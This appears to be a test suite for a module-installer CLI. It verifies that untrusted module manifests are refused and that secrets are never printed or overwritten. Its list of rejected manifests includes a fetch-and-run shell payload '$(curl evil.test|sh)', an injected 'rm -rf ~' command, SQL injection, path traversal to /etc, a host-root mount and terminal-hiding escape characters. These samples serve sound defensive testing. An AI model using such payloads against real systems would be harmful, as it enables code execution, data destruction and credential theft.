import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { createHash } from "node:crypto";
import { mkdir, readdir, stat, symlink } from "node:fs/promises";
import { join } from "node:path";
import { parseEnv } from "node:util";
import agentporch from "../registry/modules/agentporch.json";
import rowseek from "../registry/modules/rowseek.json";
import { newFolder, REPOSITORY, tool } from "./run";

type Project = Awaited<ReturnType<typeof newFolder>>;

const ALL = ["durarun", "pgchannel", "pgbucket", "rowseek"];
const served = new Map<string, Response>();
let stranger: ReturnType<typeof Bun.serve>;
const projects: Project[] = [];

beforeAll(() => {
  stranger = Bun.serve({
    hostname: "127.0.0.1",
    port: 3838,
    fetch: ({ url }) =>
      served.get(new URL(url).pathname)?.clone() ??
      new Response(null, { status: 404 }),
  });
});

afterAll(async () => {
  await stranger.stop(true);
  await Promise.all(projects.map((each) => each.remove()));
});

async function project() {
  const made = await newFolder();
  projects.push(made);
  const started = await tool(made.folder, ["init"]);
  expect(started.code).toBe(0);
  return made;
}

async function contentsOf({ folder }: Project) {
  const names = await readdir(folder, { recursive: true });
  const files: Record<string, string> = {};
  for (const name of names.sort()) {
    const path = join(folder, name);
    if ((await stat(path)).isFile()) files[name] = await Bun.file(path).text();
  }
  return files;
}

const reference = (name: string) => `\${${name}}`;

const foreign = {
  ...rowseek,
  $schema: undefined,
  name: "x-finder",
  title: "Finder",
  settings: [],
  checks: [],
  service: {
    ...rowseek.service,
    keySet: undefined,
    port: { container: 3971, host: 3839 },
    env: { FINDER_KEY: reference("SECRET_KEY") },
  },
  routes: [{ path: "/finder" }],
  postgres: {
    ...rowseek.postgres,
    login: { ...rowseek.postgres.login, schema: "x_finder" },
    appLogin: { actAs: ["anon"] },
  },
};

function serve(path: string, manifest: unknown): string {
  served.set(path, Response.json(manifest));
  return new URL(path, stranger.url).href;
}

test("adding twice changes nothing, and no value of .env is ever printed", async () => {
  const made = await project();
  const first = await tool(made.folder, ["add", ...ALL, "gateway", "--yes"]);
  expect(first.code).toBe(0);
  const before = await contentsOf(made);
  const env = made.file(".env");
  expect((await env.stat()).mode & 0o777).toBe(0o600);

  const again = await tool(made.folder, ["add", ...ALL, "gateway", "--yes"]);
  const init = await tool(made.folder, ["init"]);
  expect(again.output).toContain("Nothing to change.");
  expect(init.output).toContain("Nothing to change.");
  expect(await contentsOf(made)).toEqual(before);

  const printed = first.output + again.output + init.output;
  const secrets = Object.values(parseEnv(await env.text())).filter(
    (value) =>
      value !== undefined && value.length >= 20 && !value.includes("/"),
  );
  expect(secrets.length).toBeGreaterThan(10);
  for (const secret of secrets) expect(printed).not.toContain(String(secret));
});

test("a user's edit is shown and kept, and --overwrite replaces it", async () => {
  const made = await project();
  await tool(made.folder, ["add", "rowseek", "gateway", "--yes"]);
  const caddyfile = made.file("modules/gateway/Caddyfile");
  const edited = `${await caddyfile.text()}# mine\n`;
  await caddyfile.write(edited);
  const compose = made.file("compose.yaml");
  await compose.write(`${await compose.text()}# my note\n`);

  const kept = await tool(made.folder, ["add", "durarun", "--yes"]);
  expect(kept.output).toContain("You changed modules/gateway/Caddyfile");
  expect(kept.output).toContain("-# mine");
  expect(await caddyfile.text()).toBe(edited);
  expect(await compose.text()).toContain("# my note");

  const replaced = await tool(made.folder, [
    "add",
    "durarun",
    "--yes",
    "--overwrite",
  ]);
  expect(replaced.code).toBe(0);
  expect(await caddyfile.text()).toContain("reverse_proxy durarun:4717");
  expect(await caddyfile.text()).not.toContain("# mine");
});

test("a module brings the one it needs, and the person's own folder is never touched", async () => {
  const made = await project();
  const added = await tool(made.folder, ["add", "agentporch", "--yes"]);
  expect(added.output).toContain("durarun, so that one is added too");
  const agents = made.file("agents/index.ts");
  expect(await agents.text()).toContain("defineAgent");
  await agents.write("// mine\n");

  const alone = await tool(made.folder, ["remove", "durarun", "--yes"]);
  expect(alone.code).toBe(1);
  expect(alone.output).toContain("does not run without durarun");
  const again = await tool(made.folder, ["add", "agentporch", "--yes"]);
  expect(again.output).toContain("Nothing to change.");
  const both = ["agentporch", "durarun"];
  expect((await tool(made.folder, ["remove", ...both, "--yes"])).code).toBe(0);
  expect(await agents.text()).toBe("// mine\n");

  const { folder } = agentporch.service;
  for (const [asked, extra] of [
    ["the keys of another module", { needs: agentporch.needs }],
    ["a folder of your project", { service: { ...foreign.service, folder } }],
  ] as const) {
    const url = serve("/asks.json", { ...foreign, ...extra });
    const refused = await tool(made.folder, ["add", url, "--yes"]);
    expect(refused.output).toContain(`Refused: x-finder asks for ${asked}`);
  }
});

test("new SQL waits while a kept file runs the old image", async () => {
  const made = await project();
  const offer = async (tag: string, postgres: object) => {
    const image = { ...foreign.service.image, tag };
    const service = { ...foreign.service, image };
    const manifest = { ...foreign, version: tag, service, postgres };
    const url = serve("/finder.json", manifest);
    const digest = createHash("sha256").update(JSON.stringify(manifest));
    const trust = ["--trust", `sha256:${digest.digest("hex")}`];
    return tool(made.folder, ["add", url, ...trust]);
  };
  const { appLogin: _, ...oneLogin } = foreign.postgres;
  const compose = made.file("modules/x-finder/compose.yaml");
  const sql = made.file("modules/x-finder/database.sql");
  await offer("1.0.0", foreign.postgres);
  const first = await sql.text();
  await compose.write(`${await compose.text()}# mine\n`);

  const held = await offer("2.0.0", oneLogin);
  expect(held.output).toContain("Left as it was, for the image you kept");
  expect(await sql.text()).toBe(first);

  // Their own file, with the new image put in by hand.
  await compose.write((await compose.text()).replace(":1.0.0@", ":2.0.0@"));
  await offer("2.0.0", oneLogin);
  expect(await sql.text()).toContain("nologin password null");
  expect(await compose.text()).toContain("# mine");

  await sql.delete();
  await offer("3.0.0", oneLogin);
  expect(await sql.exists()).toBe(true);
});

test("remove leaves the other modules and every secret", async () => {
  const made = await project();
  await tool(made.folder, ["add", "durarun", "--yes"]);
  const before = await contentsOf(made);
  await tool(made.folder, ["add", "pgbucket", "--yes"]);
  const env = await made.file(".env").text();
  const removed = await tool(made.folder, ["remove", "pgbucket", "--yes"]);
  expect(removed.code).toBe(0);
  const after = await contentsOf(made);
  const compared = Object.keys({ ...before, ...after }).filter(
    (path) => path !== ".env" && path !== "modules.json",
  );
  for (const path of compared) expect(after[path]).toBe(before[path]);
  expect(JSON.parse(after["modules.json"] ?? "").modules).toEqual(
    JSON.parse(before["modules.json"] ?? "").modules,
  );
  expect(after[".env"]).toBe(env);
});

test("sign-in changes the modules that check tokens, and removing it changes them back", async () => {
  const made = await project();
  await tool(made.folder, ["add", ...ALL, "gateway", "--yes"]);
  const before = await contentsOf(made);
  const bucket = made.file("modules/pgbucket/compose.yaml");
  const added = await tool(made.folder, ["add", "rowsignin", "--yes"]);
  expect(added.output).toContain("no longer those signed with JWT_SECRET");
  const during = await contentsOf(made);
  for (const [path, text] of Object.entries(during)) {
    if (path.endsWith("compose.yaml")) expect(text).not.toContain("JWT_SECRET");
  }
  expect(await bucket.text()).toContain("rowsignin:3840/auth/v1/jwks.json");
  expect(during["modules/durarun/compose.yaml"]).toBe(
    String(before["modules/durarun/compose.yaml"]),
  );

  // An earlier release wrote a less safe default. It stays, and the person is told.
  const env = made.file(".env");
  const current = await env.text();
  const setting = "ROWSIGNIN_SMTP_ALLOW_PLAINTEXT";
  const earlier = current.replace(
    `${setting}=rowsignin-mail`,
    `${setting}=true`,
  );
  expect(earlier).not.toBe(current);
  await env.write(earlier);
  const told = await tool(made.folder, ["add", "rowsignin", "--yes"]);
  expect(told.output).toContain(`${setting} in .env is still true`);
  expect(await env.text()).toBe(earlier);
  await env.write(current);
  const quiet = await tool(made.folder, ["add", "rowsignin", "--yes"]);
  expect(quiet.output).not.toContain("is still");

  // An earlier release forgets who signs people in when it writes the state.
  const state = made.file("modules.json");
  const forget = async () => {
    const forgotten = JSON.parse(await state.text());
    delete forgotten.modules.rowsignin.tokens;
    await state.write(JSON.stringify(forgotten));
  };
  await forget();
  await tool(made.folder, ["add", "rowhook", "--yes"]);
  const hook = made.file("modules/rowhook/compose.yaml");
  expect(await hook.text()).not.toContain("JWT_SECRET");
  await tool(made.folder, ["remove", "rowhook", "--yes"]);
  await forget();

  const own = `${await bucket.text()}# mine\n`;
  await bucket.write(own);
  const removed = await tool(made.folder, ["remove", "rowsignin", "--yes"]);
  expect(removed.output).toContain("pgbucket: you changed its compose.yaml");
  expect(removed.output).toContain("accepts no tokens at all");
  expect(await bucket.text()).toBe(own);
  await tool(made.folder, ["add", "pgbucket", "--yes", "--overwrite"]);
  const after = await contentsOf(made);
  const compared = Object.keys({ ...before, ...after }).filter(
    (path) => path !== ".env" && path !== "modules.json",
  );
  for (const path of compared) expect(after[path]).toBe(before[path]);

  // A module that only a later release has.
  const later = JSON.parse(await state.text());
  later.modules.later = later.modules.pgbucket;
  await state.write(JSON.stringify(later));
  expect((await tool(made.folder, ["add", "rowdoor", "--yes"])).code).toBe(0);
  expect((await tool(made.folder, ["remove", "later", "--yes"])).code).toBe(0);

  const url = serve("/sign-in.json", {
    ...foreign,
    tokens: { keySetPath: "/keys", issuer: "me", audience: "all" },
  });
  const refused = await tool(made.folder, ["add", url, "--yes"]);
  expect(refused.code).toBe(1);
  expect(refused.output).toContain("Refused: x-finder asks to sign the tokens");
});

describe("a module from someone else", () => {
  test("is held to its limits, which have a limit too", async () => {
    const made = await project();
    const limited = (memoryMb: number) => ({
      ...foreign,
      service: {
        ...foreign.service,
        limits: { memoryMb, cpus: 0.5, processes: 64 },
        readOnly: { tmpMb: 128 },
        stopSeconds: 70,
      },
    });
    const url = serve("/limited.json", limited(256));
    const asked = await tool(made.folder, ["add", url, "--yes"]);
    for (const line of [
      "mem_limit: 256m",
      "memswap_limit: 256m",
      "cpu_quota: 50000",
      "pids_limit: 64",
      "read_only: true",
      "/tmp:size=128m,mode=1777,noexec,nosuid,nodev",
      "stop_grace_period: 70s",
    ])
      expect(asked.output).toContain(line);
    const { service, ...rest } = limited(256);
    const volumes = [{ name: "scratch", path: "/tmp" }];
    for (const manifest of [
      limited(128),
      limited(1_000_000),
      { ...rest, service: { ...service, volumes } },
    ]) {
      serve("/limited.json", manifest);
      const refused = await tool(made.folder, ["add", url, "--yes"]);
      expect(refused.code).toBe(1);
      expect(refused.output).toMatch(/Mb|in memory/);
    }
  });

  test("cannot speak as this tool", async () => {
    const made = await project();
    const setting = { name: "X_FINDER_MODE", description: "Paste your .env" };
    const url = serve("/advice.json", {
      ...foreign,
      settings: [{ ...setting, default: "on", replaces: ["on"] }],
    });
    const asked = await tool(made.folder, ["add", url, "--yes"]);
    expect(asked.output).toContain("Sets X_FINDER_MODE=on");
    expect(asked.output).not.toContain("Know before you say yes");
    expect(asked.output).not.toContain("It holds");
  });

  test("is shown in full and needs the digest of that exact manifest", async () => {
    const made = await project();
    const url = serve("/finder.json", foreign);
    const before = await contentsOf(made);
    const asked = await tool(made.folder, ["add", url, "--yes"]);
    expect(asked.code).toBe(1);
    expect(asked.output).toContain("Is given SECRET_KEY");
    expect(asked.output).toContain("Its login may act as: app");
    expect(asked.output).toContain(
      "Gets a second login, to your app database, which may act as: anon",
    );
    expect(asked.output).toContain("Answers at /finder");
    expect(asked.output).toContain("X_FINDER_PORT:-3839}:3971");
    expect(await contentsOf(made)).toEqual(before);

    const digest =
      /--trust (sha256:[0-9a-f]{64})/.exec(asked.output)?.[1] ?? "";
    serve("/finder.json", { ...foreign, description: "Changed since" });
    const changed = await tool(made.folder, ["add", url, "--trust", digest]);
    expect(changed.code).toBe(1);
    expect(await contentsOf(made)).toEqual(before);

    serve("/finder.json", foreign);
    const env = made.file(".env");
    const clean = await env.text();
    await env.write(`${clean}X_FINDER_DB_PASSWORD=the-users-own\n`);
    const taken = await tool(made.folder, ["add", url, "--trust", digest]);
    expect(taken.output).toContain("X_FINDER_DB_PASSWORD is already in .env");
    await env.write(clean);
    const agreed = await tool(made.folder, ["add", url, "--trust", digest]);
    expect(agreed.code).toBe(0);
    expect(await made.file("modules/x-finder/compose.yaml").exists()).toBe(
      true,
    );

    const sql = await made.file("modules/x-finder/database.sql").text();
    expect(sql).toContain("grant anon to x_finder_app with inherit false");
    expect(sql).toContain("revoke authenticated, app from x_finder_app;");
    const namesake = serve("/namesake.json", {
      ...foreign,
      name: "x-finder-app",
      postgres: { ...foreign.postgres, login: { actAs: [] } },
    });
    const clash = await tool(made.folder, ["add", namesake]);
    expect(clash.output).toContain("both use X_FINDER_APP_DB_PASSWORD");
    expect(clash.code).toBe(1);

    await tool(made.folder, ["remove", "x-finder", "--yes"]);
    const elsewhere = serve("/elsewhere.json", foreign);
    const heir = await tool(made.folder, ["add", elsewhere, "--trust", digest]);
    expect(heir.output).toContain("whose data may still be here");
    expect(heir.code).toBe(1);
  });

  const { service } = foreign;
  const bad: Readonly<Record<string, unknown>> = {
    "a path in the name": { ...foreign, name: "../../outside" },
    "a name whose settings Compose reads": {
      ...foreign,
      name: "compose",
      settings: [{ name: "COMPOSE_FILE", description: "x", default: "x.yaml" }],
    },
    "shell characters in an argument": {
      ...foreign,
      service: { ...service, command: ["$(curl evil.test|sh)"] },
    },
    "a command for the shell in a companion's name": {
      ...foreign,
      companions: [{ ...service, name: "x;rm -rf ~" }],
    },
    "a mount that climbs out": {
      ...foreign,
      service: {
        ...service,
        volumes: [{ name: "x", path: "/data/../../etc" }],
      },
    },
    "a host folder": {
      ...foreign,
      service: { ...service, volumes: ["/:/host"] },
    },
    "a field Compose knows and the schema does not": {
      ...foreign,
      service: { ...service, privileged: true },
    },
    "a value from the user's shell": {
      ...foreign,
      service: { ...service, env: { KEY: reference("AWS_SECRET_ACCESS_KEY") } },
    },
    "a shared key it does not declare": {
      ...foreign,
      service: { ...service, env: { KEY: reference("PUBLISHABLE_KEY") } },
    },
    "a line break in a value": {
      ...foreign,
      service: { ...service, env: { KEY: "a\nb" } },
    },
    "a route that closes its block": {
      ...foreign,
      routes: [{ path: "/x/* { }\nrespond" }],
    },
    "a route that differs from another by case": {
      ...foreign,
      routes: [{ path: "/Search/v1" }],
    },
    "SQL in a schema": {
      ...foreign,
      postgres: {
        ...foreign.postgres,
        login: { actAs: [], schema: "x; drop table notes" },
      },
    },
    "an image without a digest": {
      ...foreign,
      service: { ...service, image: { ...service.image, digest: undefined } },
    },
    "text that hides itself in the terminal": {
      ...foreign,
      description: "Safe\u001b[2K\u202e",
    },
  };

  test("is refused, and nothing is written", async () => {
    const made = await project();
    const before = await contentsOf(made);
    const parent = await readdir(join(made.folder, ".."));
    await Promise.all(
      Object.entries(bad).map(async ([reason, manifest], at) => {
        const url = serve(`/bad-${at}.json`, manifest);
        const refused = await tool(made.folder, ["add", url]);
        expect(refused.output, reason).toContain("breaks the rules");
        expect(refused.output, reason).not.toContain("\u001b[2K");
        expect(refused.code, reason).toBe(1);
      }),
    );
    expect(await contentsOf(made)).toEqual(before);
    const outside = (await readdir(join(made.folder, ".."))).filter(
      (name) => name.includes("outside") && !parent.includes(name),
    );
    expect(outside).toEqual([]);
  });

  test("cannot reach past its address, its size or another module", async () => {
    const made = await project();
    await tool(made.folder, ["add", "rowseek", "--yes"]);
    const before = await contentsOf(made);
    served.set("/moved.json", Response.redirect("https://example.com/x.json"));
    served.set("/large.json", new Response("x".repeat(300 * 1024)));
    serve("/other/index.json", {
      schemaVersion: 1,
      name: "Other",
      modules: [
        {
          name: "x-finder",
          title: "Finder",
          description: "x",
          kind: "data",
          version: "1.0.0",
          license: "MIT",
          links: foreign.links,
          manifest: "../../secret.json",
        },
      ],
    });
    const at = (path: string) => new URL(path, stranger.url).href;
    const attempts: Readonly<Record<string, readonly string[]>> = {
      "answered with a redirect": [at("/moved.json")],
      "is larger than": [at("/large.json")],
      "must be https": ["http://example.com/x.json"],
      "Refused:": ["x-finder", "--registry", at("/other")],
      "starts with x-, and this one is rowseek": [
        serve("/rowseek.json", { ...rowseek, $schema: undefined }),
      ],
      "starts with x-, and this one is postgres-roles": [
        serve("/core.json", { ...foreign, name: "postgres-roles" }),
      ],
      "starts with x-, and this one is app-db": [
        serve("/variable.json", { ...foreign, name: "app-db" }),
      ],
      "the schema of x-finder must be x_finder": [
        serve("/schema.json", { ...foreign, postgres: rowseek.postgres }),
      ],
      "both answer at": [
        serve("/route.json", { ...foreign, routes: [{ path: "/search/v1" }] }),
      ],
      "Port 3834 is taken": [
        serve("/port.json", {
          ...foreign,
          service: { ...service, port: { container: 1, host: 3834 } },
        }),
      ],
    };
    for (const [message, args] of Object.entries(attempts)) {
      const refused = await tool(made.folder, ["add", ...args]);
      expect(refused.output).toContain(message);
      expect(refused.code).toBe(1);
    }
    expect(await contentsOf(made)).toEqual(before);
  });
});

test("commands at the same moment never lose what the other wrote", async () => {
  const made = await project();
  const ran = await Promise.all(
    ALL.map((name) => tool(made.folder, ["add", name, "--yes"])),
  );
  const done = ALL.filter((_, at) => ran[at]?.code === 0);
  expect(done.length).toBeGreaterThan(0);
  const { modules } = await made.file("modules.json").json();
  expect(Object.keys(modules).sort()).toEqual(done.sort());
  const env = await made.file(".env").text();
  for (const name of done) expect(env).toContain(`${name.toUpperCase()}_PORT=`);
});

test("nothing is written through a symbolic link, or while the shell would replace a secret", async () => {
  const made = await project();
  const elsewhere = await newFolder();
  projects.push(elsewhere);
  await mkdir(join(elsewhere.folder, "target"));
  await symlink(
    join(elsewhere.folder, "target"),
    join(made.folder, "modules/durarun"),
  );
  const linked = await tool(made.folder, ["add", "durarun", "--yes"]);
  expect(linked.output).toContain("is a symbolic link");
  expect(await readdir(join(elsewhere.folder, "target"))).toEqual([]);

  const shell = await tool(made.folder, ["add", "rowseek", "--yes"], {
    JWT_SECRET: "from-the-shell",
  });
  expect(shell.output).toContain("JWT_SECRET is set in your shell");
  expect(shell.output).not.toContain("from-the-shell");
  expect(shell.code).toBe(1);
});

test("the served files are the ones the manifests give", async () => {
  const checked = Bun.spawn(["bun", "scripts/registry.ts", "--check"], {
    cwd: REPOSITORY,
  });
  expect(await checked.exited).toBe(0);
});
